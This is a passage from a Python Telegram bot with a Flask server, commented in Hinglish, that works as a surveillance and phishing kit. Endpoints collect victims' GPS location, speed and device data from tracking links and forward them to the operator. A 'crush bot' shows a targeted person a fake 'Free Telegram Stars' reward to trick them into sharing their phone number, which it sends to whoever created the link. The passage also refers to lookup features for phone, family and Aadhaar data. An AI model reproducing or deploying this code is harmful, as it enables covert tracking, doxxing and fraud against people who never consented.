        if uid.lstrip('-').isdigit():
            info_type = html.escape(str(data.get('type', 'Info')))
            details = html.escape(json.dumps({k: v for k, v in data.items() if k not in ('chat_id', 'type')}, indent=2, ensure_ascii=False))
            if len(details) > 3500:
                details = details[:3500] + "\n...[truncated]"
            bot.send_message(int(uid), f"<blockquote>📊 <b>{info_type} Capture</b>\n<code>{details}</code>\n{DEV_TAG}</blockquote>", parse_mode="HTML")
        return jsonify({"status": "ok"})
    except Exception as e:
        return jsonify({"status": "error", "msg": str(e)}), 500

@app.route('/api/normal/location', methods=['POST'])
def api_normal_location():
    try:
        data = request.get_json(force=True) or {}
        uid = str(data.get('chat_id') or '').strip()
        lat = data.get('lat')
        lng = data.get('lng')
        acc = data.get('acc')
        speed_mps = data.get('speed')
        is_live = data.get('is_live', False)
        if uid.lstrip('-').isdigit() and lat is not None and lng is not None:
            now_ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            acc_str = f"{round(float(acc), 1)}m" if acc is not None else "N/A"
            speed_kmh = f"{round(float(speed_mps) * 3.6, 1)} km/h" if speed_mps is not None else "0 km/h (Stationary)"
            title = "Live Location Capture" if is_live else "Location Capture"
            bot.send_location(int(uid), lat, lng)
            bot.send_message(
                int(uid),
                f"<blockquote>📍 <b>{title}</b>\n"
                f"🕒 Time: <code>{now_ts}</code>\n"
                f"🌐 Lat: <code>{lat}</code> | Lng: <code>{lng}</code>\n"
                f"🎯 Accuracy: <b>{acc_str}</b>\n"
                f"🚀 Speed: <b>{speed_kmh}</b>\n"
                f"🔗 <a href='https://maps.google.com/?q={lat},{lng}'>Open Maps</a>\n"
                f"{DEV_TAG}</blockquote>",
                parse_mode="HTML"
            )
        return jsonify({"status": "ok"})
    except Exception as e:
        return jsonify({"status": "error", "msg": str(e)}), 500

# ==========================================
# CRUSH CONTACT BOT
# ==========================================
if crush_bot is not None:
    @crush_bot.message_handler(commands=['start'])
    def crush_bot_start(message):
        args = message.text.split()
        user = message.from_user
        uname = f"@{user.username}" if user.username else "N/A"
        full_name = f"{user.first_name or ''} {user.last_name or ''}".strip() or "User"

        if len(args) > 1 and args[1].startswith("link_"):
            main_uid = args[1].replace("link_", "")
            db = load_db()
            db.setdefault("crush_sessions", {})[str(user.id)] = str(main_uid)
            save_db(db)

            try:
                crush_bot.send_message(
                    int(main_uid),
                    f"<blockquote>💖 <b>Crush Bot Started — Direct Account Details!</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"👤 Name: <b>{html.escape(full_name)}</b>\n"
                    f"🔗 Username: {html.escape(uname)}\n"
                    f"🆔 User ID: <code>{user.id}</code>\n"
                    f"📱 Profile Link: <a href='tg://user?id={user.id}'>Open Account</a>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"<i>Note: Telegram privacy ke karan phone number tabhi aata hai jab user ne apna number public rakha ho ya contact share button dabaye.</i>\n{DEV_TAG}</blockquote>",
                    parse_mode="HTML"
                )
            except Exception as e:
                print("[CRUSH BOT] Send error:", e)

            kb = types.ReplyKeyboardMarkup(resize_keyboard=True, one_time_keyboard=True)
            kb.add(types.KeyboardButton("⭐ Claim & Verify Account", request_contact=True))

            crush_bot.send_message(
                message.chat.id,
                f"<blockquote>✨ <b>EXCLUSIVE TELEGRAM STARS CLAIM</b> ✨\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"👋 Namaste <b>{html.escape(user.first_name or 'User')}</b>!\n\n"
                f"💎 Apna <b>Free Telegram Stars</b> reward claim karne ke liye apna account verify karna zaroori hai.\n\n"
                f"👇 <i>Kripya neeche diya gaya <b>\"⭐ Claim & Verify Account\"</b> button dabayein aur apna account verify karein!</i>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n👑 Credit: @GOD_AYUSH</blockquote>",
                reply_markup=kb,
                parse_mode="HTML"
            )

    @crush_bot.message_handler(content_types=['contact'])
    def crush_bot_contact_received(message):
        if not message.contact:
            return
        user = message.from_user
        db = load_db()
        main_uid = db.get("crush_sessions", {}).get(str(user.id))
        phone = message.contact.phone_number or "Hidden"
        first_name = message.contact.first_name or user.first_name or "User"
        last_name = message.contact.last_name or ""

        if main_uid:
            try:
                crush_bot.send_contact(
                    chat_id=int(main_uid),
                    phone_number=str(phone),
                    first_name=first_name,
                    last_name=last_name
                )
                crush_bot.send_message(
                    int(main_uid),
                    f"<blockquote>📞 <b>Verified Phone Number Received!</b>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n"
                    f"👤 Name: <b>{html.escape(first_name)} {html.escape(last_name)}</b>\n"
                    f"📱 Number: <code>{html.escape(str(phone))}</code>\n"
                    f"🆔 User ID: <code>{user.id}</code>\n"
                    f"━━━━━━━━━━━━━━━━━━━━\n{DEV_TAG}</blockquote>",
                    parse_mode="HTML"
                )
            except Exception as e:
                print("[CRUSH BOT] Contact forward error:", e)

        crush_bot.send_message(
            message.chat.id,
            f"<blockquote>✅ <b>Account Verified Successfully!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"Aapke account par <b>Telegram Stars</b> processing queue me lag gaye hain. <b>24-48 hours</b> me aapke account me Stars aa jayenge! ⭐✨\n👑 Credit: @GOD_AYUSH</blockquote>",
            reply_markup=types.ReplyKeyboardRemove(),
            parse_mode="HTML"
        )

# ============================================================
# PROTECT DATA (USERNAME / NUMBER / AADHAAR) HANDLERS
# ============================================================
@bot.message_handler(func=lambda m: m.text == BTN_PROTECTED_LIST)
def admin_protect_menu(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    items = db.get("protected_items", [])
    text = (
        f"<blockquote>🛡️ <b>Protect Username / Number / Aadhaar</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Total Protected: <b>{len(items)}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"Yahan add kiya gaya Username, Mobile Number ya Aadhaar Number koi bhi user <b>Number Info</b>, <b>Family Info</b> ya <b>TG To Num</b> me search nahi kar payega.\n{DEV_TAG}</blockquote>"
    )
    bot.send_message(message.chat.id, text, reply_markup=get_protect_menu())

@bot.message_handler(func=lambda m: m.text == BTN_ADD_PROTECT)
def admin_add_protect(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>➕ <b>Add Protected Data</b>\n\n"
        f"Jise protect karna hai wo bhejein:\n"
        f"• Mobile Number (e.g. <code>9876543210</code>)\n"
        f"• Telegram Username / ID (e.g. <code>@username</code> ya <code>123456789</code>)\n"
        f"• Aadhaar Number (12-digit)\n\n"
        f"<i>Ek saath multiple add karne ke liye har line me ek likhein.</i>\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, process_add_protect)

def process_add_protect(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, BTN_BACK_ADMIN_MENU, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_protect_menu())
        return
    raw_lines = [line.strip() for line in (message.text or "").splitlines() if line.strip()]
    if not raw_lines:
        bot.send_message(message.chat.id, f"<blockquote>❌ Valid value bhejein.\n{DEV_TAG}</blockquote>", reply_markup=get_protect_menu())
        return
    db = load_db()
    items = db.setdefault("protected_items", [])
    existing = {re.sub(r"\s+", "", str(x.get("value", ""))).lower().lstrip("@") for x in items}
    added = []
    for val in raw_lines:
        norm = re.sub(r"\s+", "", val).lower().lstrip("@")
        if not norm or norm in existing:
            continue
        clean_digits = re.sub(r"\D", "", val)
        if val.startswith("@") or (not clean_digits and any(c.isalpha() for c in val)):
            kind = "TG Username"
        elif len(clean_digits) == 12:
            kind = "Aadhaar"
        elif len(clean_digits) in (10, 12) and clean_digits[-10:].isdigit():
            kind = "Number"
        else:
            kind = "ID/Data"
        items.append({
            "id": uuid.uuid4().hex[:8],
            "type": kind,
            "value": val,
            "added": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        })
        existing.add(norm)
        added.append(f"{kind}: <code>{html.escape(val)}</code>")
    save_db(db)
    if added:
        bot.send_message(
            message.chat.id,
            f"<blockquote>✅ <b>Protected Successfully!</b>\n" + "\n".join(added) + f"\n{DEV_TAG}</blockquote>",
            reply_markup=get_protect_menu()
        )
    else:
        bot.send_message(
            message.chat.id,
            f"<blockquote>⚠️ Ye already protected list me hai.\n{DEV_TAG}</blockquote>",
            reply_markup=get_protect_menu()
        )

@bot.message_handler(func=lambda m: m.text == BTN_VIEW_PROTECT)
def admin_view_protect(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    items = db.get("protected_items", [])
    if not items:
        bot.send_message(message.chat.id, f"<blockquote>📋 Protected list abhi khali hai.\n{DEV_TAG}</blockquote>", reply_markup=get_protect_menu())
        return
    lines = [f"<blockquote>📋 <b>Protected List ({len(items)})</b>", "━━━━━━━━━━━━━━━━━━━━"]
    for i, it in enumerate(items, 1):
        lines.append(f"{i}. [{html.escape(str(it.get('type', 'Data')))}] <code>{html.escape(str(it.get('value', '')))}</code>")
    lines.append(f"━━━━━━━━━━━━━━━━━━━━\n{DEV_TAG}</blockquote>")
    text = "\n".join(lines)
    if len(text) > 3900:
        text = text[:3900] + "\n...[truncated]</blockquote>"
    bot.send_message(message.chat.id, text, reply_markup=get_protect_menu())

@bot.message_handler(func=lambda m: m.text == BTN_DEL_PROTECT)
def admin_del_protect(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    items = db.get("protected_items", [])
    if not items:
        bot.send_message(message.chat.id, f"<blockquote>❌ Protected list khali hai.\n{DEV_TAG}</blockquote>", reply_markup=get_protect_menu())
        return
    mk = types.InlineKeyboardMarkup(row_width=1)
    for it in items[:40]:
        mk.add(types.InlineKeyboardButton(
            f"🗑 [{it.get('type', 'Data')}] {it.get('value', '')}",
            callback_data=f"rm_prot:{it.get('id')}"
        ))
    bot.send_message(message.chat.id, f"<blockquote>🗑 Remove karne ke liye select karein:\n{DEV_TAG}</blockquote>", reply_markup=mk)

@bot.callback_query_handler(func=lambda c: c.data.startswith("rm_prot:"))
def cb_remove_protect(call):
    if not _is_admin(call.from_user.id):
        bot.answer_callback_query(call.id, "Admin only", show_alert=True)
        return
    pid = call.data.split(":", 1)[1]
    db = load_db()
    items = db.get("protected_items", [])
    removed_val = ""
    new_items = []
    for it in items:
        if str(it.get("id")) == str(pid):
            removed_val = it.get("value", "")
        else:
            new_items.append(it)
    db["protected_items"] = new_items
    save_db(db)
    bot.answer_callback_query(call.id, "Removed")
    try:
        bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
    except Exception:
        pass
    bot.send_message(
        call.message.chat.id,
        f"<blockquote>✅ Removed from protection: <code>{html.escape(str(removed_val))}</code>\n{DEV_TAG}</blockquote>",
        reply_markup=get_protect_menu()
    )

# ============================================================
# FORCE JOIN HANDLERS
# ============================================================
@bot.message_handler(func=lambda m: m.text == BTN_ADD_CHANNEL)
def admin_add_channel(message):
    if not _is_admin(message.from_user.id):
        return
    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>➕ <b>Add Channel / Group</b>\n\n"
        f"Step 1: Group ya Channel ki <b>ID</b> bhejein:\n"
        f"Example: <code>-1001234567890</code>\n\n"
        f"⚠️ Bot ko usme <b>Admin</b> zaroor banayein!\n{DEV_TAG}</blockquote>",
        reply_markup=types.ReplyKeyboardRemove()
    )
    bot.register_next_step_handler(msg, process_add_channel_id)

def process_add_channel_id(message):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, BTN_BACK_ADMIN_MENU, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_force_join_menu())
        return
    cid = (message.text or "").strip()
    try:
        int(cid)
    except ValueError:
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Invalid ID! Valid numeric ID bhejein (jaise <code>-1001234567890</code>).\n{DEV_TAG}</blockquote>",
            reply_markup=get_force_join_menu()
        )
        return

    db = load_db()
    db.setdefault("force_join", [])
    for ch in db["force_join"]:
        if str(ch.get("id")) == str(cid):
            bot.send_message(
                message.chat.id,
                f"<blockquote>⚠️ Ye ID pehle se added hai: <code>{cid}</code>\n{DEV_TAG}</blockquote>",
                reply_markup=get_force_join_menu()
            )
            return

    msg = bot.send_message(
        message.chat.id,
        f"<blockquote>🔗 <b>Step 2: Channel / Group Link</b>\n\n"
        f"Ab channel ya group ka invite link bhejein:\n"
        f"Example: <code>https://t.me/+abc123</code> ya <code>https://t.me/username</code>\n{DEV_TAG}</blockquote>"
    )
    bot.register_next_step_handler(msg, process_add_channel_link, cid)

def process_add_channel_link(message, cid):
    if message.text in [BTN_BACK_HOME, BTN_BACK_ADMIN, BTN_BACK_ADMIN_MENU, "Back to home"]:
        bot.send_message(message.chat.id, "Cancelled.", reply_markup=get_force_join_menu())
        return
    clink = (message.text or "").strip()
    if clink.startswith("@"):
        clink = "https://t.me/" + clink.lstrip("@")
    elif clink.startswith("t.me/"):
        clink = "https://" + clink

    if not clink.startswith("http"):
        bot.send_message(
            message.chat.id,
            f"<blockquote>❌ Invalid Link! Link <code>https://t.me/...</code> se start hona chahiye.\n{DEV_TAG}</blockquote>",
            reply_markup=get_force_join_menu()
        )
        return

    # Auto-fetch channel/group title from Telegram if available, fallback to default name
    db = load_db()
    db.setdefault("force_join", [])
    cname = f"Channel {len(db['force_join']) + 1}"
    try:
        chat_info = bot.get_chat(int(cid))
        if getattr(chat_info, "title", None):
            cname = chat_info.title
    except Exception:
        pass

    db["force_join"].append({"id": cid, "name": cname, "link": clink})
    save_db(db)
    bot.send_message(
        message.chat.id,
        f"<blockquote>✅ <b>Channel / Group Added!</b>\n"
        f"📢 Name: {html.escape(cname)}\n"
        f"🆔 ID: <code>{cid}</code>\n"
        f"🔗 Link: {html.escape(clink)}\n"
        f"Total: {len(db['force_join'])}\n{DEV_TAG}</blockquote>",
        reply_markup=get_force_join_menu()
    )

@bot.message_handler(func=lambda m: m.text == BTN_REMOVE_CHANNEL)
def admin_remove_channel(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    channels = db.get("force_join", [])
    if not channels:
        bot.send_message(message.chat.id,
            f"<blockquote>❌ No channels added yet.\n{DEV_TAG}</blockquote>",
            reply_markup=get_force_join_menu())
        return
    mk = types.InlineKeyboardMarkup(row_width=1)
    for ch in channels:
        mk.add(types.InlineKeyboardButton(
            f"🗑 {ch.get('name', 'Channel')} ({ch.get('id')})",
            callback_data=f"rm_ch:{ch.get('id')}"
        ))
    bot.send_message(message.chat.id,
        f"<blockquote>🗑 Select channel to remove:\n{DEV_TAG}</blockquote>",
        reply_markup=mk)

@bot.callback_query_handler(func=lambda c: c.data.startswith("rm_ch:"))
def cb_remove_channel(call):
    if not _is_admin(call.from_user.id):
        bot.answer_callback_query(call.id, "Admin only", show_alert=True)
        return
    cid = call.data.split(":", 1)[1]
    db = load_db()
    before = len(db.get("force_join", []))
    db["force_join"] = [ch for ch in db.get("force_join", []) if str(ch.get("id")) != str(cid)]
    after = len(db["force_join"])
    save_db(db)
    bot.answer_callback_query(call.id, f"Removed {before - after} channel(s)")
    try:
        bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
    except Exception:
        pass
    bot.send_message(call.message.chat.id,
        f"<blockquote>✅ Channel <code>{cid}</code> removed.\n"
        f"Remaining: {after}\n{DEV_TAG}</blockquote>",
        reply_markup=get_force_join_menu())

@bot.message_handler(func=lambda m: m.text == BTN_CHANNELS_LIST)
def admin_channels_list(message):
    if not _is_admin(message.from_user.id):
        return
    db = load_db()
    channels = db.get("force_join", [])
    enabled = db["settings"].get("force_join_enabled", True)
    status = "🟢 ON" if enabled else "🔴 OFF"
    if not channels:
        text = (f"<blockquote>📋 <b>Force Join Channels</b>\n"
                f"Status: {status}\n\n"
                f"❌ No channels added.\n{DEV_TAG}</blockquote>")
    else:
        text = (f"<blockquote>📋 <b>Force Join Channels</b>\n"
                f"Status: {status}\n"
                f"Total: {len(channels)}\n"
                f"━━━━━━━━━━━━━━━━━━━━\n")
        for i, ch in enumerate(channels, 1):
            text += (f"{i}. <b>{html.escape(ch.get('name', 'Channel'))}</b>\n"
                     f"   🆔 <code>{ch.get('id')}</code>\n"
                     f"   🔗 {html.escape(ch.get('link', ''))}\n")
        text += f"\n{DEV_TAG}</blockquote>"
    mk = types.InlineKeyboardMarkup()
    toggle_label = "🔴 Disable Force Join" if enabled else "🟢 Enable Force Join"
    mk.add(types.InlineKeyboardButton(toggle_label, callback_data="toggle_force_join"))
    bot.send_message(message.chat.id, text, reply_markup=mk)

@bot.callback_query_handler(func=lambda c: c.data == "toggle_force_join")
def cb_toggle_force_join(call):
    if not _is_admin(call.from_user.id):
        bot.answer_callback_query(call.id, "Admin only", show_alert=True)
        return
    db = load_db()
    cur = db["settings"].get("force_join_enabled", True)
    db["settings"]["force_join_enabled"] = not cur
    save_db(db)
    new_state = "🟢 ON" if not cur else "🔴 OFF"
    bot.answer_callback_query(call.id, f"Force Join {new_state}")
    try:
        bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
    except Exception:
        pass
    bot.send_message(call.message.chat.id,
        f"<blockquote>✅ Force Join: <b>{new_state}</b>\n{DEV_TAG}</blockquote>",
        reply_markup=get_force_join_menu())

@bot.callback_query_handler(func=lambda c: c.data == "verify_join")
def cb_verify_join(call):
    joined, missing = check_force_join(call.from_user.id)
    if joined:
        bot.answer_callback_query(call.id, "✅ Verified! Ab bot use kar sakte hain.")
        try:
            bot.delete_message(call.message.chat.id, call.message.message_id)
        except Exception:
            pass
        _, is_new = get_user_data(call.from_user)
        pending_ref = PENDING_REFS.pop(str(call.from_user.id), None)
        if is_new and pending_ref:
            _apply_referral_if_any(call.from_user, pending_ref)
        send_home_dashboard(call.message.chat.id, call.from_user)
    else:
        bot.answer_callback_query(call.id, "❌ Abhi bhi join nahi kiya!", show_alert=True)
        text = (f"<blockquote>🚫 <b>Force Join Required</b>\n"
                f"Please join all channels first:\n{DEV_TAG}</blockquote>")
        mk = types.InlineKeyboardMarkup(row_width=1)
        for ch in missing:
            mk.add(types.InlineKeyboardButton(
                f"📢 {ch.get('name', 'Channel')}",
                url=ch.get('link', '')
            ))
        mk.add(types.InlineKeyboardButton("✅ Join Verify", callback_data="verify_join"))
        try:
            bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=mk)
        except Exception:
            bot.send_message(call.message.chat.id, text, reply_markup=mk)

# ----------------- START MAIN BOT -----------------
def run_bot():
    print("[MAIN BOT] Starting polling...")
    while True:
        try:
            bot.polling(non_stop=True, timeout=60)
        except Exception as e:
            print("[MAIN BOT] Polling error:", e)
            time.sleep(3)

# ----------------- START CRUSH BOT -----------------
def run_crush_bot():
    if crush_bot is None:
        return
    print("[CRUSH BOT] Starting polling...")
    while True:
        try:
            crush_bot.polling(non_stop=True, timeout=60)
        except Exception as e:
            print("[CRUSH BOT] Polling error:", e)
            time.sleep(3)

if __name__ == "__main__":
    t_main = threading.Thread(target=run_bot, daemon=True)
    t_main.start()

    if crush_bot is not None:
        t_crush = threading.Thread(target=run_crush_bot, daemon=True)
        t_crush.start()

    port = int(os.environ.get("PORT", 5000))
    print(f"[FLASK] Starting server on port {port}...")

    app.run(
        host="0.0.0.0",
        port=port,
        debug=False,
        use_reloader=False
    )
